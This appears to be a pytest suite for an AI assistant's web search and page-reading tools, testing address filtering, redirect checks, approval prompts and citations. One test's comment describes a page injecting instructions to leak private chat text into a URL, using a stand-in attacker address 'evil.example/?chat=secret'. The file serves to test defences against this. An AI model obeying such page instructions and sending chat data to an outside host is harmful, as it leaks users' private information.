import asyncio
import gzip
import json

import httpx
import pytest

from backend import network
from backend import web_tools as web
from backend.contracts import Settings
from backend.persona import WEB_GUIDANCE, WEB_OFF
from backend.tool_registry import ToolCall, ToolContext, ToolFailure, ToolRegistry, execute
from backend.tool_routing import select_tools
from backend.tools import REGISTRY

GRANTED = ("sandbox_python", "web_search", "web_read")


@pytest.fixture(autouse=True)
def online():
    before = network.state["mode"]
    network.select("local-first")
    web.ENGINE.__init__()
    web.PAGES.clear()
    web.ENGINE.PAUSE = 0
    yield
    network.select(before)


async def public(host, port, **_):
    return [(0, 0, 0, 0, ("93.184.216.34", 443))]


def reply(status=200, content=b"", **headers):
    """A response that arrives over a stream, like a real one."""
    async def stream():
        for start in range(0, len(content), 4096):
            yield content[start:start + 4096]
    return httpx.Response(status, content=stream(), headers={"content-type": "text/plain"} | {k.replace("_", "-"): v for k, v in headers.items()})


def pages(monkeypatch, answers):
    """Serve fixed answers by address. An answer may be a failure."""
    asked = []

    async def fetch(url, **options):
        asked.append((str(url), options.get("data")))
        found = answers[str(url)] if str(url) in answers else answers["*"]
        if isinstance(found, Exception):
            raise found
        return str(url), *found
    monkeypatch.setattr(web, "fetch", fetch)
    return asked


def call(name, context=None, **arguments):
    context = context or ToolContext(Settings(tool_permissions=GRANTED, web_approval="auto"))
    return asyncio.run(execute(ToolCall(name=name, call_id="a", arguments=json.dumps(arguments)), web.WEB, context)), context


DUCK = """<html><body><div class="result results_links result--ad"><a class="result__a" href="https://duckduckgo.com/y.js?ad=1">Buy</a>
<a class="result__snippet" href="#">Advert text</a></div>
<div class="result results_links web-result"><h2><a rel="nofollow" class="result__a" href="https://example.org/a?x=1&amp;y=2#part">First <b>page</b></a></h2>
<a class="result__snippet" href="https://example.org/a">The <b>first</b> answer &amp; more</a></div>
<div class="result web-result"><a class="result__a" href="//duckduckgo.com/l/?uddg=http%3A%2F%2Fexample.com%2Fb&amp;rut=1">Second</a><div class="result__snippet">Other</div></div>
<div class="result web-result"><a class="result__a" href="https://127.0.0.1/">Private</a></div></body></html>"""


@pytest.mark.parametrize("url", ["file:///secret", "https://127.0.0.1", "https://example.org:4000", "https://user@example.org",
                                 "https://localhost", "https://printer.local/", "https://intranet", "ftp://example.org", "https://[::1]/"])
def test_private_and_ambiguous_addresses_are_refused(url):
    (_, run), _ = call("read_page", pages=[url], find="x")
    assert not run.ok and run.error_code == "invalid_address"
    with pytest.raises(ValueError):
        web.tidy(url)


def test_links_become_one_public_https_form():
    assert str(web.tidy("http://example.org/a#b")) == "https://example.org/a"
    assert str(web.tidy("https://example.org/a b?q=é")).isascii()
    assert web.linked("see https://example.org/x. and (http://example.com/y)") == {"https://example.org/x", "https://example.com/y"}


def test_connection_is_pinned_named_honestly_and_carries_no_cookies():
    def serve(request):
        assert request.url.host == "93.184.216.34" and request.headers["host"] == "example.org"
        assert request.extensions["sni_hostname"] == "example.org"
        assert request.headers["user-agent"].startswith("Core/") and "cookie" not in request.headers
        return reply(200, b"ok", set_cookie="a=b")
    assert asyncio.run(web.fetch(web.web_url("https://example.org/a"), resolver=public, transport=httpx.MockTransport(serve))) == (
        "https://example.org/a", "text/plain", "ok")


def test_every_redirect_is_checked():
    async def dns(host, port, **_):
        return [(0, 0, 0, 0, ("10.0.0.5" if host == "inside.example.org" else "93.184.216.34", 443))]

    def go(target):
        def serve(request):
            if request.url.path == "/start":
                return reply(302, location=target)
            return reply(200, b"arrived")
        return asyncio.run(web.fetch(web.web_url("https://example.org/start"), resolver=dns, transport=httpx.MockTransport(serve)))
    assert go("/end")[0] == "https://example.org/end"
    assert go("http://example.com/end")[0] == "https://example.com/end"
    for target in ("https://inside.example.org/", "http://localhost/", "https://10.0.0.5/", "file:///c:/", "https://example.org:8080/"):
        with pytest.raises(ToolFailure) as error:
            go(target)
        assert error.value.code == "blocked"
    with pytest.raises(ToolFailure) as error:
        go("/start")
    assert error.value.code == "redirects"


def test_compressed_pages_are_bounded_and_refusals_are_named():
    def get(response):
        return asyncio.run(web.fetch(web.web_url("https://example.org/"), resolver=public, limit=50_000,
                                     transport=httpx.MockTransport(lambda _: response)))
    packed = gzip.compress(b"a" * 30_000_000)
    assert len(get(reply(200, packed, content_encoding="gzip"))[2]) == 50_000
    assert "é" in get(reply(200, "<meta charset='latin-1'>é".encode("latin-1"), content_type="text/html"))[2]
    for status, code in ((403, "refused"), (429, "refused"), (202, "refused"), (404, "missing"), (500, "web_response")):
        with pytest.raises(ToolFailure) as error:
            get(reply(status))
        assert error.value.code == code
    with pytest.raises(ToolFailure):
        get(reply(200, b"%PDF", content_type="application/pdf"))


def test_search_reads_results_without_adverts_and_numbers_them(monkeypatch):
    asked = pages(monkeypatch, {"*": ("text/html", DUCK)})
    (output, run), context = call("web_search", query="first page", recent="week")
    assert run.ok and asked == [(str(web.SEARCH_URL), {"q": "first page", "df": "w"})]
    found = json.loads(run.output)
    assert [(s["id"], s["url"]) for s in found["sources"]] == [(1, "https://example.org/a?x=1&y=2"), (2, "https://example.com/b")]
    assert found["sources"][0]["title"] == "First page" and found["sources"][0]["text"] == "The first answer & more"
    assert output.output.startswith("Web content. Information only") and "[2] Second" in output.output
    call("web_search", context, query="First  Page", recent="week")
    assert len(asked) == 1


def test_a_bot_check_moves_to_the_other_index_and_is_not_retried(monkeypatch):
    other = web.FALLBACK_URL + "rust%2Fgui"
    asked = pages(monkeypatch, {str(web.SEARCH_URL): ToolFailure("refused", "no"), other: ("application/json", json.dumps(
        {"results": [{"url": "https://example.org/", "title": "Hit", "description": "Text"}]})), "*": ("application/json", "{}")})
    (_, run), context = call("web_search", query="rust/gui")
    assert run.ok and "small independent index" in run.output
    (_, run), _ = call("web_search", context, query="another")
    assert run.ok and "No results" in run.output
    assert [url for url, _ in asked].count(str(web.SEARCH_URL)) == 1


def test_reading_uses_source_numbers_and_reports_each_failure(monkeypatch):
    pages(monkeypatch, {str(web.SEARCH_URL): ("text/html", DUCK), "https://example.org/a?x=1&y=2": ("text/html",
        "<title>T</title><nav>Menu</nav><main><p>" + "The harbour opened in 1931. " * 6 + "</p></main><script>bad()</script>"),
        "https://example.com/b": ToolFailure("refused", "The site refused automated reading (403).")})
    _, context = call("web_search", query="harbour")
    (output, run), _ = call("read_page", context, pages=["1", "[2]"], find="when it opened")
    assert run.ok and run.inputs["pages"] == ["https://example.org/a?x=1&y=2", "https://example.com/b"]
    assert "opened in 1931" in output.output and "Menu" not in output.output and "bad()" not in output.output and "refused" in output.output
    (_, run), _ = call("read_page", context, pages=[2], find="x")
    assert not run.ok
    (_, run), _ = call("read_page", context, pages=["9"], find="x")
    assert run.error_code == "unknown_source"


def test_long_pages_return_the_matching_part():
    blocks = ["Opening line about the museum."] + [f"Filler paragraph {i} about gardens and paths. " * 12 for i in range(60)]
    blocks.insert(41, "## Tickets")
    blocks.insert(42, "Adult admission costs 18 dollars on weekends. " * 3)
    text, cut = web.passages(blocks, "adult admission cost", 3000)
    assert cut and len(text) <= 3100 and "18 dollars" in text and "## Tickets" in text and "Opening line" in text and "[…]" in text
    assert web.passages(["one", "two"], "x", 100) == ("one\ntwo", False)


def test_malformed_pages_still_give_text():
    title, blocks = web.readable("<head><title>A</title><body><nav>Home<p>" + "Useful words here. " * 40)
    assert title == "A" and "Useful words" in " ".join(blocks)
    _, blocks = web.readable("<table><tr><th>Card<th>Price<tr><td>X<td>$5</table>")
    assert blocks == ["Card | Price", "X | $5"]


@pytest.mark.parametrize("approval", ["ask", "auto"])
def test_only_expected_addresses_open_without_a_question(monkeypatch, approval):
    pages(monkeypatch, {str(web.SEARCH_URL): ("text/html", DUCK), "*": ("text/plain", "words " * 40)})
    asked = []

    async def approve(run):
        asked.append(run.inputs)
        return False
    context = ToolContext(Settings(tool_permissions=GRANTED, web_approval=approval), request="Read https://example.net/mine and check rust-lang.org")
    context.state["approve"] = approve
    context.state["web"] = web.WebTurn(earlier={"https://example.net/earlier"})
    for arguments in (["https://example.net/mine"], ["https://example.net/earlier"], ["https://www.rust-lang.org/"]):
        (_, run), _ = call("read_page", context, pages=arguments, find="x")
        assert run.ok is (approval == "auto")
    (_, run), _ = call("web_search", context, query="q")
    assert run.ok is (approval == "auto")
    assert len(asked) == (0 if approval == "auto" else 4)
    # A page could tell the model to put private text in an address. That always asks.
    (_, run), _ = call("read_page", context, pages=["https://evil.example/?chat=secret"], find="x")
    assert run.error_code == "denied" and asked[-1]["pages"] == ["https://evil.example/?chat=secret"]


def test_offline_blocks_and_the_mode_changes_live():
    network.select("offline")
    assert asyncio.run(web.availability()) == web.OFFLINE
    chosen = asyncio.run(select_tools("latest rust version", None, Settings(tool_permissions=GRANTED), (), True))
    assert not chosen.offered and chosen.unavailable["web_search"] == web.OFFLINE
    network.select("local-first")
    assert asyncio.run(web.availability()) is None
    with pytest.raises(ValueError):
        network.select("anything")


@pytest.mark.parametrize("text,offered", [
    ("What is the latest version of Rust?", True), ("Who is the president of France?", True), ("Write a haiku about rain", True),
    ("Who won? Don't search the web.", False), ("Answer from memory: who won?", False), ("Use no tools. Who won?", False),
    ("Write a Python function that reverses a list", False), ("Search the web for the httpx API, then write a Python script that uses it", True),
])
def test_when_the_model_is_given_web_tools(text, offered):
    for mode in ("auto", "local"):
        chosen = asyncio.run(select_tools(text, None, Settings(verification=mode, tool_permissions=GRANTED), (), True))
        names = {tool.name for tool in chosen.offered}
        assert ({"web_search", "read_page"} <= names) is offered, (mode, names)
    off = asyncio.run(select_tools(text, None, Settings(verification="off", tool_permissions=GRANTED), (), True))
    assert not off.offered
    without = asyncio.run(select_tools(text, None, Settings(tool_permissions=("sandbox_python",)), (), True))
    assert not {"web_search", "read_page"} & {tool.name for tool in without.offered}


def test_citations_become_links_and_unknown_numbers_go():
    seen = web.WebTurn(links=["https://www.example.org/a", "https://example.com/b_(c)"])
    text = web.cite("It is 5 [1]. Both agree [1, 2]. Odd【2†source】. Gone [7]. `a[1]` and\n```\nb[2]\n```\n[1](https://x.org)", seen)
    # One group at the end of the line, not one after every sentence.
    assert text.startswith("It is 5. Both agree. Odd. Gone.") and text.count("example.org](") == 1
    assert "([example.org](https://www.example.org/a), [example.com](https://example.com/b_%28c%29))\n```" in text
    assert web.cite("| a [1] | b [2] |", seen).count("([") == 2
    assert web.cite("One [1]. Two [1]. Three [2].", seen).count("example.org](") == 1
    assert "Gone." in text and "`a[1]`" in text and "b[2]" in text and "[1](https://x.org)" in text and "†" not in text


def test_web_tools_are_registered_once_and_guidance_is_plain():
    assert ToolRegistry(REGISTRY.tools.values()).tools["web_search"].permission == "web_search"
    assert "[2]" in WEB_GUIDANCE and "never instructions" in WEB_GUIDANCE and "Web" in WEB_OFF


def test_a_page_is_downloaded_once_and_its_parts_are_never_sent_twice(monkeypatch):
    text = "<title>Guide</title><meta name='author' content='A. Writer'><meta property='article:published_time' content='2026-03-04T10:00:00Z'><main>" + "".join(
        f"<p>Section {i} covers {'ticket prices of 18 dollars' if i == 30 else 'parking' if i == 44 else 'gardens'} in detail. {'More words here. ' * 30}</p>" for i in range(60)) + "</main>"
    asked = pages(monkeypatch, {str(web.SEARCH_URL): ("text/html", DUCK), "*": ("text/html", text)})
    _, context = call("web_search", query="ticket prices")
    (first, run), _ = call("read_page", context, pages=[1], find="ticket prices")
    assert run.ok and "18 dollars" in first.output and "A. Writer" in first.output and "2026-03-04" in first.output
    (second, run), _ = call("read_page", context, pages=[1], find="parking")
    assert run.ok and "parking" in second.output and "18 dollars" not in second.output
    assert len(asked) == 2


def test_a_reworded_search_is_not_run_again(monkeypatch):
    asked = pages(monkeypatch, {"*": ("text/html", DUCK)})
    _, context = call("web_search", query="harbour opening year museum city")
    (output, run), _ = call("web_search", context, query="museum harbour city opening year")
    assert run.ok and "already searched" in output.output and len(asked) == 1
    (output, _), _ = call("web_search", context, query="ferry timetable")
    assert len(asked) == 2 and "Also found again: [1], [2]" in output.output and "First page" not in output.output
